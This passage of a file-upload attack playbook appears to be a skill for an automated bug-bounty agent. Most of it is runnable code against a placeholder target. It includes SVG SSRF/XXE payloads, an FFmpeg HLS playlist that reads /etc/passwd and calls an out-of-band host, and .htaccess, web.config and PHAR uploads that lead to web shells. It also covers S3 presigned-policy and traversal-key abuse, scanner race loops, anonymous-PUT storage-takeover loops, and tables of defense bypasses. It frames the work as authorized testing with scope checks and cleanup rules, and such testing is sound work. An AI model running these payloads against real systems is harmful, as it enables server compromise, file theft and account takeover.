| FFmpeg (server-side video) | HLS playlist with external references | `.m3u8` referencing `file:///etc/passwd` or `http://169.254.169.254/`; `concat:` and `subfile:` protocols | SSRF and arbitrary file read |
| ExifTool before 12.38 (CVE-2021-22204) | Perl code injection through DjVu/JPEG metadata | Crafted metadata with Perl expressions in a filename or field | RCE; common in background metadata-stripping pipelines |
| Sharp.js / libvips | SVG processing with external references | SVG with `<use href="http://attacker/...">` or image references | SSRF when Sharp processes SVG input |

```bash
# platform first: oob_create(purpose="SVG image processor SSRF", ttl_minutes=30)
# read url and host_hint from the result, then embed them in the SVG
T=https://target.example
curl -sS -o /tmp/svg.body -w 'svg status=%{http_code}\n' \
  -F 'file=@/tmp/ssrf.svg;type=image/svg+xml' "$T/api/avatar"
# follow up: oob_hits(token="<token>", after_id=0, wait_seconds=60)
```

```python
python3 - <<'PY'
exec(open("/tmp/obs_upload.py").read())
token, host = "replace-with-token", "replace-with-host-hint"
url = "http://%s.%s/" % (token, host)
open("/tmp/ssrf.svg", "wb").write(svg_ssrf(url))
open("/tmp/xxe.svg", "wb").write(svg_xxe("file:///etc/passwd"))
for path, ct, endpoint in (("/tmp/ssrf.svg", "image/svg+xml", "avatar"),
                           ("/tmp/xxe.svg", "image/svg+xml", "avatar")):
    data = open(path, "rb").read()
    up = upload(data, filename=path.split("/")[-1], content_type=ct,
                url="https://target.example/api/" + endpoint)
    print(path, fmt(up))
PY
```

```bash
# FFmpeg HLS: the playlist travels inside a container; point it at the collaborator and at a local file
# operator path: ffmpeg builds the container (not in the image)
printf '#EXTM3U\n#EXT-X-MEDIA-SEQUENCE:1\n#EXTINF:1,\nhttp://<token>.<host>/seg.ts\n#EXTINF:1,\nfile:///etc/passwd\n#EXT-X-ENDLIST\n' > /tmp/evil.m3u8
ffmpeg -y -f lavfi -i color=c=black:s=64x64:d=1 -i /tmp/evil.m3u8 -c copy /tmp/evil.avi 2>/dev/null || true
# in-image fallback: append the playlist to a minimal RIFF header; demuxers that scan for #EXTM3U still find it
python3 - <<'PY'
hdr = (b"RIFF" + (0).to_bytes(4, "little") + b"AVI " + b"LIST" + (4).to_bytes(4, "little") + b"hdrl")
open("/tmp/evil.avi", "wb").write(hdr + b"\n" + open("/tmp/evil.m3u8", "rb").read())
PY
curl -sS -o /tmp/v.body -w 'avi status=%{http_code}\n' \
  -F 'file=@/tmp/evil.avi;type=video/x-msvideo' "$T/api/videos"
```

Artifact inspection, because the SSRF may be visible only in the rendered output:
- Download the processed video or thumbnail and grep it for the fetched content: `curl -s "$SERVED" | strings | grep -E 'root:x:|aws_secret|ami-id'`. `strings` is in the image (binutils).
- Operator path: `ffmpeg -i processed.mp4 -vf fps=1 frame-%03d.png` and read the frames; the article's file read appeared on screen in the video.
- A `200` with a plausible artifact can still contain the bug: inspect the artifact, not the response.

Image-memory probes (Test 4 of the recon sequence) use the same endpoint: upload the
minimal-header files and download each result; a different served hash per upload with the
same input means uninitialized memory in the output, which is a memory disclosure, not a
crash.

```python
python3 - <<'PY'
exec(open("/tmp/obs_upload.py").read())
for name, data in (("gif_min", b"GIF89a;"), ("png_min", png_min()), ("jpeg_min", jpeg_min())):
    up = upload(data, filename=name + "." + name.split("_")[0], content_type="image/" + name.split("_")[0])
    dl = fetch(urllib.parse.urljoin(BASE, up["stored"])) if up.get("stored") else {}
    print(name, fmt(up), "| served sha", dl.get("sha"), "len", dl.get("len"))
PY
```

## Test 8: Config uploads, PHAR and deserialization triggers

```bash
T=https://target.example
# directory-scoped server configuration changes what the upload directory executes
printf 'AddType application/x-httpd-php .gif\n' > /tmp/.htaccess
curl -sS -o /dev/null -w 'htaccess status=%{http_code}\n' \
  -F 'file=@/tmp/.htaccess;type=text/plain;filename=.htaccess' "$T/api/upload"
printf 'auto_prepend_file=/uploads/evil.gif\n' > /tmp/.user.ini
curl -sS -o /dev/null -w 'user_ini status=%{http_code}\n' \
  -F 'file=@/tmp/.user.ini;type=text/plain;filename=.user.ini' "$T/api/upload"
# web.config for IIS: enable the handler for a harmless extension
printf '<?xml version="1.0"?><configuration><system.webServer><handlers><add name="x" path="*.gif" verb="*" modules="IsapiModule" scriptProcessor="%%windir%%\\system32\\inetsrv\\asp.dll" resourceType="File"/></handlers></system.webServer></configuration>' > /tmp/web.config
curl -sS -o /dev/null -w 'webconfig status=%{http_code}\n' \
  -F 'file=@/tmp/web.config;type=application/xml;filename=web.config' "$T/api/upload"
# then request an uploaded payload file through the directory with the new mapping
curl -sS -o /tmp/exec.out -w 'payload status=%{http_code}\n' "$T/uploads/shell.gif"
```

```bash
# PHAR: build needs a php binary (operator install); in-image fallback is a prebuilt archive
php -d phar.readonly=0 -r '$p=new Phar("/tmp/evil.phar");$p->startBuffering();$p["x"]="x";$p->setStub("GIF89a<?php __HALT_COMPILER(); ?>");$p->setMetadata(["cmd"=>"id"]);$p->stopBuffering();'
cp /tmp/evil.phar /tmp/evil.jpg
curl -sS -o /dev/null -w 'phar_upload status=%{http_code}\n' \
  -F 'file=@/tmp/evil.jpg;type=image/jpeg' "$T/api/upload"
# trigger: any filesystem function that accepts a user path
curl -sS -o /tmp/phar.out -w 'phar_trigger status=%{http_code}\n' \
  "$T/api/thumbnail?path=phar:///uploads/evil.jpg/x"
```

Rules for this family:
- A config file upload is a finding only when it changes behaviour for the upload
  directory and a second request proves the change (payload executes, output shows command
  output). Upload acceptance alone is storage.
- PHAR construction genuinely needs PHP; if neither a PHP binary nor a prebuilt archive is
  available, record the config-file and path-parameter observations as facts and do not
  claim deserialization. The trigger still needs a filesystem function reachable with a
  user-controlled path (`file_exists`, `is_dir`, `fopen`, `getimagesize`), which is the part
  to enumerate.
- Preference order in the chain: config upload (RCE without a second bug) beats PHAR
  (needs a trigger) beats a path parameter that merely reflects.

## Test 9: Direct-to-cloud presigned flows

The policy, not the form, decides what is allowed. Decode it before uploading anything;
then attack the fields the policy does not constrain.

Storage-specific attacks:

| Storage | Attack | Technique | Impact |
|---|---|---|---|
| S3 presigned POST | Content-Type override | Set `Content-Type: text/html` in the upload; the policy may not constrain it | Stored XSS from the bucket origin, which serves HTML directly |
| S3 object key injection | Path traversal in the key | User-controlled blob name `../other-bucket/config.json` in an SDK without URL encoding | Cross-bucket write |
| S3 bucket misconfiguration | Public-read ACL plus enumerable keys | `GET /` on the bucket domain; sequential or predictable object keys | Mass data exfiltration |
| Azure Blob metadata | Metadata header injection | User-controlled metadata values reflected into response headers | Header injection, cache poisoning |
| Local filesystem | Symlink following | An uploaded archive contains symlinks and extraction follows them outside the upload directory | Arbitrary file read or overwrite |
| CDN cache poisoning | Upload controls the cache key | Upload with `Content-Type: text/html` plus a predictable CDN path; the CDN caches and serves it | Persistent XSS through the CDN for every user of that path |
| GCS XML API traversal | `../` in a blob name not URL-encoded by the SDK | The SDK builds the URL with an unencoded slash; GCS resolves `..` server side | Cross-bucket write through path normalization |
| Content-document IDOR | Enumerate document ids through the query API (SOQL), then download through the document servlet (`/sfc/servlet.shepherd/document/download/{id}`) | The download servlet skips per-row ACL | Mass private file exfiltration |

```bash
T=https://target.example
# read the policy the server hands to the browser, then decode it
curl -sS "$T/api/upload/presign" -H "Authorization: Bearer $TOK" -o /tmp/presign.json
jq -r '.policy // .post.policy' /tmp/presign.json | base64 -d | jq .
jq '.url // .endpoint, .fields // .post' /tmp/presign.json
```

```python
python3 - <<'PY'
exec(open("/tmp/obs_upload.py").read())
import base64, json
signed = json.load(open("/tmp/presign.json"))
POLICY_B64 = signed.get("policy") or signed.get("post", {}).get("policy", "")
policy = json.loads(base64.b64decode(POLICY_B64))
print(json.dumps(policy, indent=2))
# conditions are what you can move; anything not in conditions is free
for c in policy.get("conditions", []):
    print("condition:", c)
PY
```

```bash
BUCKET=https://target-bucket.s3.amazonaws.com
# S3 POST with an overridden type and a traversal key, using the signed fields
curl -sS -o /dev/null -w 'post status=%{http_code}\n' "$BUCKET" \
  -F key='uploads/../evil.html' -F 'Content-Type=text/html' \
  -F policy="$(jq -r '.post.policy' /tmp/presign.json)" \
  -F x-amz-algorithm="$(jq -r '.post["x-amz-algorithm"]' /tmp/presign.json)" \
  -F x-amz-credential="$(jq -r '.post["x-amz-credential"]' /tmp/presign.json)" \
  -F x-amz-date="$(jq -r '.post["x-amz-date"]' /tmp/presign.json)" \
  -F x-amz-signature="$(jq -r '.post["x-amz-signature"]' /tmp/presign.json)" \
  -F 'file=@/tmp/meta.png;type=text/html'
# PUT-style presign: the signed URL fixes method and key, but not every header
curl -sS -o /dev/null -w 'put status=%{http_code}\n' -X PUT -T /tmp/meta.png \
  -H 'Content-Type: text/html' "$PRESIGNED_PUT_URL"
# does the bucket enumerate?
curl -sS -o /tmp/list.xml -w 'list status=%{http_code}\n' "$BUCKET/"
grep -oE '<Key>[^<]+</Key>' /tmp/list.xml | head -20
```

```bash
# fetch the object back as an anonymous visitor and read the served headers
curl -sS -D /tmp/obj.h -o /tmp/obj.bin "$BUCKET/uploads/evil.html"
grep -iE '^(content-type|content-disposition|x-content-type-options|server):' /tmp/obj.h
```

Proof for this family is a read-back as the wrong principal: anonymous GET of an object
that should be private, an object under a key the policy did not allow, or an object served
with the attacker-chosen `Content-Type`. A policy that constrains `Content-Type`, `key` and
`Content-Disposition` in its conditions is not bypassable here; stop and record the fact.

## Test 10: Resumable protocols and processing races

Metadata validated at init is often not re-checked at finalize: swap the type and filename
late, or change the chunks between statements.

```bash
T=https://target.example
# tus: create with benign metadata, then declare something else at the end
curl -sS -D /tmp/tus.h -o /dev/null -X POST "$T/files" \
  -H 'Tus-Resumable: 1.0.0' -H 'Upload-Length: 64' \
  -H 'Upload-Metadata: filename cHJvYmUuanBn,filetype aW1hZ2UvanBlZw=='   # probe.jpg / image/jpeg
ID=$(grep -i '^location:' /tmp/tus.h | tr -d '\r' | sed 's#.*/##')
curl -sS -o /dev/null -w 'chunk status=%{http_code}\n' -X PATCH "$T/files/$ID" \
  -H 'Tus-Resumable: 1.0.0' -H 'Upload-Offset: 0' \
  -H 'Content-Type: application/offset+octet-stream' --data-binary @/tmp/html_body.bin
curl -sS -o /tmp/tus.body -w 'finalize status=%{http_code}\n' -X POST "$T/files/$ID/finalize" \
  -H 'Content-Type: application/json' -d '{"filename":"shell.php","content_type":"text/html"}'
```

Benign chunks can also be uploaded and the last chunk or the complete call pointed at a
different source; the finished object is what the pipeline trusts.

```bash
# S3 multipart: complete with a different Content-Type than the parts were uploaded with
curl -sS -o /dev/null -X POST "$T/api/mpu/start" -H 'Content-Type: application/json' \
  -d '{"key":"uploads/probe.bin","content_type":"application/octet-stream"}'
curl -sS -o /dev/null -X POST "$T/api/mpu/complete" -H 'Content-Type: application/json' \
  -d '{"upload_id":"<id>","parts":[{"ETag":"\"<etag>\"","PartNumber":1}],"content_type":"text/html","key":"uploads/probe.html"}'
```

```python
python3 - <<'PY'
exec(open("/tmp/obs_upload.py").read())
# race the scanner: upload, then request the stored URL immediately and repeatedly
up = upload(b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*",
            filename="eicar.com", content_type="text/plain")
url = urllib.parse.urljoin(BASE, up.get("stored", "")) if up.get("stored") else ""
if url:
    hits = 0
    for i in range(40):
        d = fetch(url)
        if d["status"] == 200 and b"EICAR" in d.get("raw", b""):
            hits += 1
        time.sleep(0.05)
    print("window_hits=%d/40 url=%s" % (hits, url))
    note("/tmp/upload_log.tsv", "race\thits=%d/%d" % (hits, 40))
PY
```

Race rules: the window is only evidence when the same URL is blocked a few seconds later
(quote both responses). Use a harmless marker (EICAR, not live malware), cap the loop, and
stop when the service degrades. A file that is never retrievable before the scan is a
working asynchronous gate, which belongs in false positives.

## Test 11: Serving contexts and stored XSS verification

The same bytes behave differently in each consumer. Test every consumer the product uses,
and read the headers that decide it.

```bash
URL=https://target.example/uploads/probe.svg
curl -sS -D /tmp/s.h -o /tmp/s.bin "$URL"
grep -iE '^(content-type|content-disposition|x-content-type-options|content-security-policy|cross-origin-resource-policy):' /tmp/s.h
```

```bash
# browser evidence the platform keeps: a supervised session, protected artifacts
# browser_session(action="open")
# browser_session(action="navigate", lease_id=<id>, url="https://target.example/uploads/probe.svg")
# browser_session(action="screenshot", lease_id=<id>)
```

In-image fallback for script-context tests (Playwright is already installed globally as
`@playwright/mcp` and `playwright-cli`): navigate to the served URL, evaluate a fetch into
a blob URL, and check whether the script runs in the app origin.

```bash
playwright-cli --help >/dev/null 2>&1 && echo "playwright-cli available"
# the global install needs NODE_PATH when the script is not run from the global prefix
NODE_PATH="$(npm root -g)" URL="$URL" node - <<'JS'
const { chromium } = require("playwright");
(async () => {
  const b = await chromium.launch();
  const p = await b.newPage();
  p.on("dialog", async d => { console.log("DIALOG:", d.message()); await d.dismiss(); });
  await p.goto(process.env.URL, { waitUntil: "load" }).catch(e => console.log("nav:", e.message));
  const blobRuns = await p.evaluate(async (u) => {
    const r = await fetch(u);
    const t = await r.blob();
    const burl = URL.createObjectURL(new Blob([await t.text()], { type: "text/html" }));
    const f = document.createElement("iframe");
    f.src = burl;
    document.body.appendChild(f);
    return true;
  }, process.env.URL).catch(e => e.message);
  console.log("blob_iframe:", blobRuns);
  await b.close();
})();
JS
```

Serving-context matrix:

| Consumer | What decides execution | Test |
|---|---|---|
| Direct navigation | Served Content-Type, `nosniff`, CSP | Load the URL in a browser session, check origin and console |
| Image tag (`<img src>`) | SVG is an image context: script does not run; raster formats never script | Do not report `<img>` SVG as XSS |
| Object/embed/iframe | Browser renders the served type in that context | Load through the exact tag the product uses |
| XHR plus blob URL | Client code reads bytes and builds a blob; the blob type is chosen by script | Evaluate the blob pattern in the page context |
| Download + local open | `Content-Disposition: attachment` still permits a saved HTML file to run from `file://` | Only report if the victim opens it; low value alone |
| Email attachment | Mail client sanitization | Out of scope on most programs |

Stored XSS is a finding when a second principal views the surface: use two accounts from
`obsidra_test_account` (the uploader and the viewer), keep the viewer's session clean, and
capture the execution artifact plus the viewer's origin. Rendering in your own preview is
self-XSS until someone else's session sees it.

## Test 12: Object-storage takeover on discovered hosts

Object-storage-backed subdomains frequently accept anonymous write methods on the target's
own domain, which turns a host-discovery list into an arbitrary upload primitive.

```bash
for h in $(cat /tmp/subdomains.txt); do
  printf '%-40s ' "$h"
  curl -sS -o /dev/null -m 10 -w 'PUT=%{http_code} ' -X PUT \
    --data-binary 'obsidra-put-marker' "https://$h/obs-put-marker.txt"
  curl -sS -o /tmp/g.body -m 10 -w 'GET=%{http_code} ' "https://$h/obs-put-marker.txt"
  curl -sS -o /dev/null -m 10 -w 'OPTIONS=%{http_code}\n' -X OPTIONS "https://$h/"
done
```

```bash
# confirm the write is durable and served, then remove your marker (cleanup is part of the proof)
curl -sS -D - "https://cdn-victim.example/obs-put-marker.txt" | head -20
curl -sS -o /dev/null -w 'delete status=%{http_code}\n' -X DELETE \
  "https://cdn-victim.example/obs-put-marker.txt"
```

Rules: write one uniquely named text marker, never overwrite existing objects, never
upload a script to a production CDN path that serves users, and delete the marker. The
finding is anonymous write plus anonymous read of the same object on the target's domain;
a 200 on PUT without a readable GET is still a write primitive but needs the read-back to
price the impact.

## Defense-bypass pairs

| Defense | Bypass technique | Why it works |
|---|---|---|
| Extension allowlist (`.jpg`, `.png`, `.gif`) | Double extension `shell.php.jpg` with server exec config, or `.phtml`/`.pht` not in the list | The allowlist is incomplete, and Apache `AddHandler` processes the first extension |
| Content-Type header check | Set `image/jpeg` but send a PHP/HTML body | Content-Type is client supplied and trivially forged |
| Magic-byte validation | Prepend `GIF89a` or `FF D8 FF` to the payload | Magic bytes are the first few bytes; the payload follows a valid header |
| Image re-encoding (resize, strip) | Exploit the re-encoder itself (ImageMagick RCE, GD memory leak, FFmpeg SSRF) | The defense is the attack surface, and the processing libraries have CVEs |
| File size limit | Gzip or zip bomb: a few bytes expand to gigabytes; or many small requests | The size check sees compressed data, or there is no rate limit |
| Antivirus or CDR scanning | Race the scanner before it completes; password-protected archives | The async scan pipeline has a window, and encrypted content is opaque |
| Filename sanitization (strip `../`) | Double encoding `%252e%252e%252f`, Unicode normalization, or a null byte before the extension | Single-pass stripping misses encoded variants, and normalization happens after the check |
| Allowlisted upload directory | Write `.htaccess`, `web.config` or `.user.ini` into the upload directory | Config files in the upload directory change server behaviour for that directory |
| Extension blocklist (deny `.php`, `.asp`) | Use less-known executable extensions: `.phtml`, `.pht`, `.php7`, `.shtml`, `.jspx` | Blocklists are never complete; each server has obscure executable extensions |
| Image decode validation (must be a valid image) | A polyglot that is a valid image and contains an executable payload | The GIF89a polyglot with the JS comment trick passes decode and executes |
| Separate CDN or cookieless domain for uploads | Find XSS on a CDN domain that shares the `*.example.com` wildcard cookie scope | Cookie scope may still overlap, or the CDN domain sits in the CSP trust list |

## Core payloads

Web shells and configs:
- PHP: a GIF polyglot (starts with `GIF89a`) followed by PHP that prints a marker; read it back served as PHP.
- `.htaccess` mapping an extension to code (`AddType`/`AddHandler`); `.user.ini` with `auto_prepend_file`/`auto_append_file` for PHP-FPM.
- ASP and JSP equivalents where supported; IIS `web.config` to enable a handler.

Stored XSS:
- SVG with `onload`/`onerror` served as `image/svg+xml` or `text/html`.
- An HTML file with script served as `text/html`, or sniffed when `nosniff` is missing.

Archive attacks:
- Zip slip: entries with `../../` to escape the extraction directory; a symlink-in-zip pointing outside; nested zips.
- Zip bomb: extreme compression ratios to exhaust the processor.

Metadata abuse:
- Oversized EXIF/XMP/IPTC blocks to trigger parser flaws.
- EXIF GPS data surviving the pipeline: upload to each surface and verify stripping.
- Payloads in document properties of Office or PDF files rendered by previewers.

## Advanced techniques

Header manipulation:
- Force inline rendering with a type plus `Content-Disposition: inline`; the server must accept both from the upload.
- Cache poisoning through a CDN whose cache key misses `Vary` on `Content-Type` or `Content-Disposition`.

Gem and framework auto-setters:
- CarrierWave defines a `remote_<field>_url=` setter on any mounted uploader, which triggers a server-side URL fetch (SSRF); `<field>_cache=` can inject paths.
- Active Storage passes attacker-controlled transformation parameters to the ImageMagick command line.
- When these setters pass through deserialization (import or export features), they bypass attribute allowlists.

## Special contexts

E2EE messaging clients:
The server cannot sanitize encrypted content, so all parsing happens client side. Every
filename, MIME type and embedded URL extracted from an encrypted message is
attacker-controlled input. Test every field for path traversal, format confusion and
injection. Cross-app file writes are the dangerous pivot: a write primitive from app A plus
a DLL search-path weakness in app B is RCE.

Rich text editors:
Trix, CKEditor and TinyMCE have several attachment subclasses. When one subclass is
sanitized the siblings may not be. ContentAttachment and blob attachments in ActionText had
different sanitizer coverage, tracked as CVE-2024-32464. Test each attachment type
independently.

Mobile clients:
Mobile SDKs send nonstandard MIME types and metadata. Capture the upload request (the
recording proxy already captures it, and `traffic_get` returns the raw pair); check whether
the S3/GCS destination has public-read objects with enumerable keys. Mobile apps often use
sequential ids or timestamps in object keys instead of UUIDs.

Serverless and CDN:
Direct-to-bucket uploads with Lambda or Workers post-processing. Verify that security
decisions are not delegated to the frontend, and that CDN caching of uploaded content uses
correct cache keys and headers. Test whether the uploaded Content-Type propagates to the
CDN-served response.

Self-proxy endpoints:
Image proxies (`/proxy?url=`), link unfurlers and OEmbed endpoints that fetch and re-serve
attacker content from the app's own origin. Combined with `eval()` of the response or a
Content-Type confusion, these become XSS gadgets with no traditional upload.

## Tooling and in-image fallbacks

None of these tools is the procedure. The image carries `curl`, `python3`, `jq`, `strings`
(binutils), `unzip`, `ripgrep`, `nmap` and a globally installed Playwright
(`@playwright/mcp`, `playwright-cli`). The rest are operator conveniences; without them the
blocks above still run, and a missing binary is never a blocked finding.

| Tool | Operator install | In-image fallback |
|---|---|---|
| sqlmap (for the SQLi parts of an importer) | Present in the shipped image for manual use; upgrade freely | The SQL injection skill's curl and python3 blocks |
| exiftool | `apt-get install libimage-exiftool-perl` | python3 stamps PNG `tEXt` and JPEG COM (this file); GPS-specific claims need the operator path |
| ffmpeg | `apt-get install ffmpeg` | The python3 container writer plus `strings` and `curl` on the processed artifact |
| ImageMagick | `apt-get install imagemagick` | The target itself is the processor; reproduce transforms only to explain the diff |
| php CLI (PHAR builder) | `apt-get install php-cli` | Prebuilt archive if one exists, else record the fact; PHAR construction needs PHP |
| mitmproxy (mobile capture) | `pip install mitmproxy` | The recording proxy capture plus `traffic_get`, then curl the same request |
| Burp Intruder (filename and character loops) | Operator install; not in the image | The bash and python3 loops in Tests 2, 3, 4 and the race loop in Test 10 |

## Validation

1. Demonstrate execution or rendering of active content: the web shell reachable with its marker output, or the SVG/HTML executing JS when viewed, in a session you do not control for stored XSS.
2. Show the filter bypass: the upload accepted despite the restriction, with the sent bytes and the retrieved file proving which layer was bypassed.
3. Prove the header weakness: inline rendering without `nosniff`, or a reflected content type, quoted from the served response.
4. Show the pipeline gap: access before the scan completed (the same URL blocked later), or extraction outside the intended directory, proved by reading the escaped file.
5. Provide reproducible steps: raw upload request and raw retrieval request, including the multipart boundary, filename, declared type and the payload marker.
6. For server-side processing, the artifact is the evidence: the callback with its token, or the fetched file content inside the rendered output.
7. For names or paths, prove the effect, not the string: a stored path containing `..` is a fact, a file read from outside the directory is a finding.

## False positives

- Upload stored but never served back, or always served as an attachment with strict `nosniff`.
- Converters run in locked-down sandboxes with no external IO and no script engines.
- AV or CDR blocks the payload and quarantines it; access before the scan is impossible by design.
- The upload is served from an isolated cookieless domain with no session context to steal.
- A 200 on upload is storage, not execution; the recorder's bar for this class is that the file executes or a stored script runs.
- The pipeline re-encoded the file and the payload is gone; compare the served bytes before claiming anything.
- A CSP sandbox or `Content-Disposition: attachment` on the serving path blocks the script even when the bytes are right.
- SVG loaded through an image tag cannot run script; only the contexts in Test 11 apply.
- A `Content-Type` stored as object metadata is not authoritative if the serving layer overrides it; read the final response headers.
- A sanitizer that strips the DTD or the external entity defeats XXE even when the SVG is accepted.
- Zip slip entries accepted but extraction rejected after normalization; the read-back decides.
- Different served output for the same malformed image can be legitimate metadata (timestamps, compression) rather than a memory leak; require content variance that carries sensitive data.
- Rendering your own upload in your own preview is self-XSS; the finding needs a second principal.

## Chain to impact

The end impact is always one of: remote code execution on the application stack or the
media toolchain host; persistent cross-site scripting and session or token exfiltration
through served uploads; server memory disclosure through malformed images in a transcoding
pipeline; malware distribution through public storage or a CDN; data loss or corruption
through overwrite or zip slip; service degradation through archive bombs; or privacy
violation through unstripped EXIF GPS and device metadata on public uploads.

| Chain | Steps | Impact |
|---|---|---|
| Upload to RCE | Extension bypass, then request the shell URL and get command output | Full server compromise |
| Upload to stored XSS | SVG or HTML polyglot, served inline from the app origin, script runs for a second user | Session theft, account takeover |
| Upload to SSRF | Crafted video or image, the server-side processor follows an external reference | Internal network reach, cloud metadata theft |
| Upload to XXE | DOCX, XLSX or SVG with an external entity, the server-side XML parser resolves it | File read, SSRF |
| Upload to deserialization | PHAR archive disguised as an image, triggered through `phar://` in a filesystem function | RCE through PHP object injection |
| Upload to path traversal to DLL hijack | Attachment with a traversal filename writes a DLL into a target app directory, the victim launches that app | RCE without victim interaction with the upload app |
| Upload to memory disclosure | Malformed image makes the transcoder read an uninitialized buffer and serve leaked heap | Server memory exfiltration (tokens, keys, other users' data) |
| Upload to cross-app file write | A JDBC connection URL creates a file on disk, SSRF reaches an internal management endpoint (for example Jolokia), and an MLet loads the written JAR (the Kafka Connect chain) | RCE on managed services |
| Upload to storage takeover | Anonymous PUT on an object-storage subdomain, then anonymous GET on the target's domain | Content injection on the target origin, phishing, malware hosting |

Corpus examples of each step reaching impact: `synack-006` keeps a PHP payload in the byte
range an ImageMagick resize leaves untouched while the extension stays `.php`; `synack-004`
renders IPTC caption HTML unescaped on a gallery page; `synack-023` makes FFmpeg fetch
`file:///etc/passwd` and shows the file content in the processed video; `synack-026` writes
an ASPX shell through `AddFile()` into an executable directory; `vendor-008` runs script
from a PDF font matrix in an embedded PDF.js viewer; `synack-010` and `vendor-018` are the
traversal mechanics behind filename-based reads.

## Evidence bar

The recorder's minimum for this class: the file executes or a stored script runs, and
storage alone is not enough. What that means in captures:

- The raw upload: method, path, multipart boundary, name and filename fields, declared Content-Type, the payload bytes and their sha256, and the marker string the payload would emit.
- The server response with the stored URL, `Location` header or object key; and the raw GET of that URL with `Content-Type`, `Content-Disposition`, `X-Content-Type-Options` and the served sha256.
- The pipeline diff: uploaded bytes versus served bytes, with the byte ranges that survived, when the server re-encodes.
- Execution proof as execution, not as status: the marker output in the response body, the command output, or the browser artifact (origin, dialog, screenshot from `browser_session`).
- Stored XSS with two principals: the uploader account and the viewing account from `obsidra_test_account`, the exact URL the viewer loaded, and the artifact showing execution in the viewer's origin.
- SSRF or XXE with the full 32-hex token from `oob_create` and the hit fields (`id`, `proto`, `remote_addr`, `host`, `path` or `headers`, `received_at`), plus the artifact when the read is visible in rendered output.
- Names and paths proved by read-back: the escaped file's contents fetched through a real route, not the string in the stored path.
- Storage findings proved by the A/B request pair: anonymous GET of an object that requires auth, or anonymous PUT plus anonymous GET of the marker on the target domain.
- Metadata findings proved twice: the metadata present in the served bytes, and the third-party surface rendering it.
- Negatives go to `record_fact` with the matrix row, the exact bytes sent and `confidence` marked `inferred` unless the means were exhausted.

Rejected as evidence: an upload 200 with no retrieval, a shell stored but served as text,
`Content-Type` from the upload request (it is client supplied), a payload accepted by an
image decoder with no second consumer, a race window with no blocked follow-up, your own
preview rendering your own payload, and any claim that a rebuild of the pipeline was not
actually observed.

## Platform execution path

1. `chain-building` with `vulnclass="insecure-file-uploads"` for the chain shape and the proof bar before spending the round.
2. `program_intel` with `action="scope"` (platform plus handle) to confirm the upload host and storage domain are in scope; `action="detail"` when the payout table decides how far to take a storage finding.
3. `traffic_search` with `host` and `body_contains="multipart/form-data"` to find the upload request, and `traffic_get` with the row `id` for the raw multipart body before rebuilding it.
4. `oob_create` with a `purpose` naming the pipeline (`SVG avatar processor SSRF`, `FFmpeg HLS file read`) and a short `ttl_minutes`; embed `url` in the payload, then `oob_hits` with `token`, `after_id` and `wait_seconds` until the callback arrives or the budget is spent.
5. `obsidra_test_account` with `action="plan"` then `action="register"` for the second principal that views the payload, and `action="list"` to keep the uploader and viewer separate.
6. `browser_session` with `action="open"`, `action="navigate"` to the served URL and `action="screenshot"` for a protected execution artifact; the tool keeps the evidence pointer and provenance.
7. `record_fact` per pipeline verdict: extension preserved, type reflected, re-encode survival, stored URL public, metadata stripped, callback received, `confidence` observed or inferred.
8. `report_finding` with `vulnclass`, `name` (class plus endpoint, at most 96 characters), `severity`, `summary`, `evidence` (the raw upload, served headers and execution artifact), `description` (root cause at the validation layer), `impact` (the execution or rendered script for a real user) and `remediation`.
9. `bind_finding_traffic` with the standalone `finding_id` and `traffic_refs` roles `baseline` (benign upload and its served file), `proof` (payload upload and execution) and `supporting` (pipeline diff or storage listing); then `get_finding_traffic` and `update_finding_report`.
10. `honeypot_check` before writing to an unfamiliar storage host, and cleanup of your own markers before the finding is filed.

## Corpus basis

Mechanisms above that come from a public write-up, with the record id in `WRITEUP-CORPUS.jsonl`:

| Id | What it establishes here |
|---|---|
| `synack-006` | Validation-axis confusion: Content-Type and magic checked, extension attacker-controlled; a server-side resize strips EXIF but leaves filler regions byte-identical, so recover the pipeline by uploading, downloading, diffing and reproducing locally; upload acceptance is not execution. |
| `synack-004` | Image metadata is attacker-controlled input: IPTC caption read with `getimagesize` and injected into an HTML attribute after `html_entity_decode`; a decode-after-store step re-enables characters; test per output context and read the metadata back after upload. |
| `synack-023` | The media pipeline is the attack surface: an AVI carrying an HLS playlist makes FFmpeg fetch `file:///etc/passwd`, and the fetched content appears in the rendered artifact, so inspect output frames rather than the upload response. |
| `synack-026` | Upload into an executable directory plus the client artifact as a specification: `AddFile()` writes uploads where they execute, and the shipped source names the sinks to test. |
| `vendor-008` | A viewer that code-generates from document metadata is an upload-to-XSS primitive: a PDF font matrix reaches `Function()`, and the executing origin decides the impact. |
| `synack-010` | Filename and path traversal mechanics: anchor on a file the app is observed to use, increment depth, try single and double encoding, and treat a directory request as enumeration on Java. |
| `vendor-018` | Application-specific separators defeat character-stripping sanitizers: the fix added the delimiter, so diff patched builds to find the primitive when generic traversal is blocked. |
| `given-003` | An upload handler on a retired endpoint executed commands while every response stayed a fixed 400; the proof had to be out of band, and an identical response is not non-execution. |
| `given-004` | A rejection message can be a success notification: the validator handled the payload before refusing it, so negative verdicts are unproven, not disproof. |

## Pro tips

1. Keep proofs minimal: a tiny SVG or HTML for XSS, a single-line PHP or ASP where relevant.
2. Always capture the download response headers and the final MIME; that decides browser behaviour.
3. When a file-write primitive has a limited path budget, survey other installed apps for DLL or dylib hijack targets that fit the remaining characters.
4. Build minimal-header-only files (GIF header with no data, PNG IHDR plus IEND) to probe for uninitialized memory in server transcoders; each upload returns different heap content when the bug is present.
5. In presigned flows, decode the base64 policy JSON to find unconstrained fields; constrain every header and object key server side.
6. For archives, extract in a jail with an explicit allowlist; drop symlinks and reject traversal.
7. Test the finalize and complete steps in resumable flows; many validations run only at init.
8. Verify background processors with EICAR and tiny polyglots before assuming a scanner exists.
9. When you cannot get execution, aim for stored XSS or header-driven script execution.
10. Validate that CDNs honour attachment and nosniff; CDN configuration is often owned by a different team than application security.
11. On PHP targets, test the `phar://` prefix on every filesystem function that accepts a user path: `file_exists`, `is_dir` and `fopen` all trigger deserialization.
12. When a platform patches one upload XSS vector, audit every sibling attachment class for the same gap; sanitizer fixes are rarely comprehensive.
13. For video upload targets, always test FFmpeg HLS injection: embed an `.m3u8` playlist inside an AVI, point it at the OOB listener and at `file:///etc/passwd`, and check both the callback and the rendered frames for leaked data.
14. Check pipeline parity across properties: the main product may strip EXIF while the support community, admin panel or partner portal uses a different pipeline that preserves metadata.
15. Test URL fragment and parameter confusion on file-serving URLs: replace `:large` with `%23.html` or `;.html`; servers and browsers may disagree about what the extension is.
